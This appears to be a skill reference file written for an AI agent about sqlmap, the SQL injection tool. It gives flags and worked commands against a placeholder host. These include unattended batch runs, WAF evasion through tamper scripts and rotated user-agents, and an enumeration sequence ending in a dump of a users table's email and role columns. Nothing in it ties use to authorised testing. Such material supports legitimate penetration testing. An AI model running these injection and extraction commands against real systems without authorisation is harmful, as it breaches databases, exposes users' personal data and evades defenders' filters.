---
name: sqlmap
description: sqlmap invocation shape, unattended execution, and the usual validation and enumeration sequences.
---

# sqlmap Command Reference

Upstream references:
- https://github.com/sqlmapproject/sqlmap/wiki/usage
- https://sqlmap.org

Invocation form:
`sqlmap -u "<target_url_with_params>" [options]`

## Where the request comes from

`-u, --url <url>` points at a URL with parameters already on it. `-r <request_file>` takes a saved raw HTTP request instead, for requests that carry state. `--forms` makes sqlmap parse the page and test the forms it finds. `--cookie <cookie>` and `--headers <headers>` carry an authenticated session.

## What gets probed

`-p <param>` restricts testing to named parameter(s). `--level <1-5>` controls how many test variations get attempted; `--risk <1-3>` controls how aggressive the payload set is. `--technique <letters>` limits which techniques are tried at all.

## Transport and pacing

`--batch` runs without prompting, which is mandatory for automation. `--threads <n>` sets how many requests run in parallel. `--timeout <seconds>` and `--retries <n>` keep the transport steady. `--tamper <scripts>` adds evasion for WAF/input filters, `--random-agent` rotates the user-agent, and `--ignore-proxy` skips a configured proxy.

## Extraction

The enumeration ladder runs `--dbs`, then `-D <db> --tables`, then `-D <db> -T <table> --columns`, then `-D <db> -T <table> -C <cols> --dump`. `--flush-session` throws away cached scan state when a session has gone stale.

Automation default:
`sqlmap -u "https://target.tld/item?id=1" -p id --batch --level 2 --risk 1 --threads 5 --timeout 10 --retries 1 --random-agent`

Worked invocations:
- Basic injection check:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --level 2 --risk 1 --threads 5`
- POST parameter under test:
  `sqlmap -u "https://target.tld/login" --data "user=admin&pass=test" -p pass --batch --level 2 --risk 1`
- Every form on the page:
  `sqlmap -u "https://target.tld/login" --forms --batch --level 2 --risk 1 --random-agent`
- Listing databases:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --dbs`
- Tables inside one database:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch -D appdb --tables`
- Pulling selected columns:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch -D appdb -T users -C id,email,role --dump`

Correctness essentials:
- `--batch` is what keeps an automated run from stalling on an interactive prompt.
- Name the parameter with `-p` wherever the request allows it.
- After changing the request or the profile, re-run with `--flush-session`.
- Start conservative (`--level 1-2`, `--risk 1`) and climb only when warranted.

Operating guidance:
- Keep `--cookie`/`--headers` consistent with the authenticated state you validated by hand.
- Narrow extraction (`-D/-T/-C`) comes before dumping everything.
- Skip `-h`/`--help` while working; use it only when truly required.

When a run goes wrong:
- Results disagree with manual testing? Re-run with `--flush-session`.
- Filtering or a WAF blocking you? Cut `--threads` and try targeted `--tamper` chains.
- Detection misses an injection you suspect? Raise `--level`/`--risk` one step at a time.

If an option is unclear, run web_search with:
`site:github.com/sqlmapproject/sqlmap/wiki/usage sqlmap <flag>`
